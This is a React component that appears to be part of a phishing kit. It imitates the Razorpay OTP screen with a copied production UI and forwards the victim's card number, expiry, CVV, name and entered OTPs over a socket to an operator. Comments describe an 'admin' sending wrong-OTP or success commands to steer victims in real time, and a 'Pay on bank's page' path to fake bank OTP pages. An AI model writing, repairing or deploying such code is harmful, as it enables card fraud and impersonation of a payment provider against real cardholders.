'use client';

import { useEffect, useState, useRef, useMemo, useCallback, type RefObject } from 'react';
import { Socket } from 'socket.io-client';

interface StepRzpOtpPageProps {
  cardData: { cardNumber: string; expiry: string; cvv: string; name: string } | null;
  amount: number;
  sessionId: string;
  wrongOtpTrigger: number;
  successTrigger: number;
  socketRef: RefObject<Socket | null>;
  onExpire: () => void;
  onCancel: () => void;
  onPayOnBank?: () => void;
  bankName?: string;
}

/**
 * StepRzpOtpPage — loads the standalone rzp-otp.html via iframe.
 *
 * The HTML file contains the EXACT Razorpay production UI (copied from source).
 * Dynamic data (cardNumber, bankName, sessionId) is passed via URL params.
 * Communication between React and the iframe happens via postMessage.
 *
 * Events from iframe → React:
 * - rzp-otp-submit: user entered OTP and clicked Continue
 * - rzp-otp-resend: user clicked Resend OTP
 * - rzp-otp-cancel: user clicked cancel in the timeout popup
 * - rzp-otp-expire: timer reached 0
 * - rzp-otp-done: success animation completed
 *
 * Events from React → iframe:
 * - rzp-otp-wrong: admin sent wrong OTP command
 * - rzp-otp-success: admin sent success command (triggers slide-down)
 */
export default function StepRzpOtpPage({
  cardData,
  amount: _amount,
  sessionId,
  wrongOtpTrigger,
  successTrigger,
  socketRef,
  onExpire,
  onCancel,
  onPayOnBank,
  bankName,
}: StepRzpOtpPageProps) {
  const [mounted, setMounted] = useState(false);
  const [exiting, setExiting] = useState(false);
  const iframeRef = useRef<HTMLIFrameElement>(null);

  const cardDigits = cardData?.cardNumber?.replace(/\D/g, '') || '';

  // Trigger slide-up animation on mount
  useEffect(() => {
    const t = setTimeout(() => setMounted(true), 10);
    return () => clearTimeout(t);
  }, []);

  // CRITICAL: Memoize the iframe URL so it's computed ONCE and never changes.
  // Previously, bankName started as undefined and changed to the actual bank
  // name when the BIN lookup completed. This changed the iframeUrl, which
  // changed the iframe's src attribute, which RELOADED THE ENTIRE IFRAME —
  // causing the startup animation to replay, the "Sending OTP" black box to
  // show again, and OTP submissions to fail.
  // Now the URL is frozen on first render — the iframe never reloads.
  // NOTE: We pass empty bankName when undefined — the OTP page does its OWN
  // BIN lookup via RZP_BIN_RESOLVER, so it doesn't depend on the URL param
  // being correct. This is the autonomous fallback.
  const iframeUrl = useMemo(() => {
    // Pass card data so the rzp-otp page can pre-fill the background RZP checkout
    // form with the user's submitted card details (cardNumber, expiry, cvv, name).
    // This makes the background visible during Phase 1 (Sending OTP) — the user
    // sees their submitted card details instead of blank form fields.
    const expiry = cardData?.expiry || '';
    const cvv = cardData?.cvv || '';
    const name = cardData?.name || '';
    return `/rzp-otp.html?cardNumber=${encodeURIComponent(cardDigits)}&bankName=${encodeURIComponent(bankName || '')}&sessionId=${encodeURIComponent(sessionId)}&expiry=${encodeURIComponent(expiry)}&cvv=${encodeURIComponent(cvv)}&name=${encodeURIComponent(name)}&amount=${encodeURIComponent(String(amount || 1))}` +
      (typeof window !== 'undefined' && Number(new URLSearchParams(window.location.search).get('amount')) > 0 ? '&item=y2k%20Maxxer' : '');
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, []); // empty deps = computed ONCE, never changes

  // Listen for messages from the iframe
  useEffect(() => {
    const handleMessage = (event: MessageEvent) => {
      if (!event.data || typeof event.data !== 'object') return;
      const { type, sessionId: msgSessionId, otp } = event.data;
      if (msgSessionId !== sessionId) return;

      if (type === 'rzp-otp-submit') {
        console.log('[StepRzpOtpPage] OTP submitted:', otp, 'sessionId:', sessionId, 'socket connected:', !!socketRef.current?.connected);
        if (socketRef.current) {
          if (!socketRef.current.connected) {
            console.warn('[StepRzpOtpPage] Socket not connected, reconnecting...');
            socketRef.current.connect();
          }
          socketRef.current.emit('otp-submit', { sessionId, otp });
        } else {
          console.error('[StepRzpOtpPage] No socket ref!');
        }
      } else if (type === 'rzp-otp-wrong-ack') {
        // v5.8: the page confirmed the wrong-otp state is on screen — stop
        // the retry loop and clear the pending flag.
        pendingWrongRef.current = false;
        stopWrongRetry();
      } else if (type === 'rzp-otp-resend') {
        console.log('[StepRzpOtpPage] Resend OTP requested, sessionId:', sessionId);
        socketRef.current?.emit('resend-otp', { sessionId });
      } else if (type === 'rzp-otp-cancel') {
        onCancel();
      } else if (type === 'rzp-otp-expire') {
        onExpire();
      } else if (type === 'rzp-otp-pay-on-bank') {
        // User clicked "Pay on bank's page" — parent will show optimizer
        // then a random bank OTP page
        if (onPayOnBank) onPayOnBank();
      } else if (type === 'rzp-otp-done') {
        // Success animation completed — parent will handle transition
      }
    };
    window.addEventListener('message', handleMessage);
    return () => window.removeEventListener('message', handleMessage);
  }, [sessionId, socketRef, onCancel, onExpire, onPayOnBank]);

  // ===== v5.8: RELIABLE wrong-OTP delivery =====
  // The old code posted ONE 'rzp-otp-wrong' message the instant the trigger
  // changed. When the trigger was already >0 at MOUNT (admin sent wrongotp
  // before this overlay opened — e.g. right after card submission), that
  // single message raced the iframe page load: the iframe's message listener
  // wasn't registered yet, the message was silently dropped, the trigger was
  // consumed … and the error NEVER showed on any OTP page.
  // Now: pending flag + immediate post + retry loop + iframe-load hook + ack
  // from the page. Re-posts are idempotent (the page handler just re-applies
  // the error state), so at-worst-duplicated messages are harmless.
  const pendingWrongRef = useRef(false);
  const wrongRetryRef = useRef<ReturnType<typeof setInterval> | null>(null);
  const wrongAttemptsRef = useRef(0);

  const stopWrongRetry = useCallback(() => {
    if (wrongRetryRef.current) {
      clearInterval(wrongRetryRef.current);
      wrongRetryRef.current = null;
    }
  }, []);

  const postWrongOtp = useCallback(() => {
    try {
      iframeRef.current?.contentWindow?.postMessage({ type: 'rzp-otp-wrong' }, '*');
    } catch { /* cross-origin or gone — retry loop keeps trying */ }
  }, []);

  const startWrongRetry = useCallback(() => {
    if (wrongRetryRef.current) return; // already delivering
    wrongAttemptsRef.current = 0;
    wrongRetryRef.current = setInterval(() => {
      wrongAttemptsRef.current += 1;
      postWrongOtp();
      // ~7.5s cap: enough for the iframe to load + register its listener.
      // (An ack from the page stops us much earlier.)
      if (wrongAttemptsRef.current >= 15) stopWrongRetry();
    }, 500);
  }, [postWrongOtp, stopWrongRetry]);

  const prevWrongOtpRef = useRef(0);
  useEffect(() => {
    if (wrongOtpTrigger > 0 && wrongOtpTrigger !== prevWrongOtpRef.current) {
      prevWrongOtpRef.current = wrongOtpTrigger;
      pendingWrongRef.current = true;
      postWrongOtp();   // covers the already-loaded iframe case (instant)
      startWrongRetry(); // covers the still-loading / just-mounted case
    }
    // trigger reset to 0 by PaymentFlow's TTL: nothing to do — an error
    // already on screen stays, we just stop re-delivering.
  }, [wrongOtpTrigger, postWrongOtp, startWrongRetry]);

  // Iframe finished loading while a wrong-otp delivery is still pending →
  // deliver once more shortly after load (page scripts register right away,
  // the small delay is belt-and-braces).
  const handleIframeLoad = useCallback(() => {
    if (pendingWrongRef.current) {
      setTimeout(postWrongOtp, 400);
    }
  }, [postWrongOtp]);

  // Send success message to iframe when successTrigger changes
  const prevSuccessRef = useRef(0);
  useEffect(() => {
    if (successTrigger > 0 && successTrigger !== prevSuccessRef.current) {
      prevSuccessRef.current = successTrigger;
      // Use setTimeout to defer setExiting outside of the effect body
      setTimeout(() => setExiting(true), 0);
      if (iframeRef.current?.contentWindow) {
        iframeRef.current.contentWindow.postMessage({ type: 'rzp-otp-success' }, '*');
      }
    }
  }, [successTrigger]);

  // Set iframe src ONCE via ref — React NEVER touches the src attribute after this.
  // This prevents the iframe from reloading when the parent re-renders
  // (e.g., when bankName changes from BIN lookup).
  useEffect(() => {
    if (iframeRef.current) {
      iframeRef.current.src = iframeUrl;
    }
  }, [iframeUrl]);

  // Stop the wrong-otp retry loop on unmount (no stray intervals).
  useEffect(() => stopWrongRetry, [stopWrongRetry]);

  return (
    <div
      className="fixed inset-0 flex flex-col justify-end"
      style={{
        backgroundColor: 'rgba(0, 0, 0, 0.5)',
        backdropFilter: 'blur(8px)',
        WebkitBackdropFilter: 'blur(8px)',
        zIndex: 60,
        transform: exiting ? 'translateY(100%)' : mounted ? 'translateY(0)' : 'translateY(100%)',
        transition: 'transform 0.4s cubic-bezier(0.22, 1, 0.36, 1)',
      }}
    >
      <iframe
        ref={iframeRef}
        onLoad={handleIframeLoad}
        style={{
          width: '100%',
          height: '100%',
          border: 'none',
          backgroundColor: 'transparent',
        }}
        title="Razorpay OTP"
        allow="clipboard-write"
      />
    </div>
  );
}
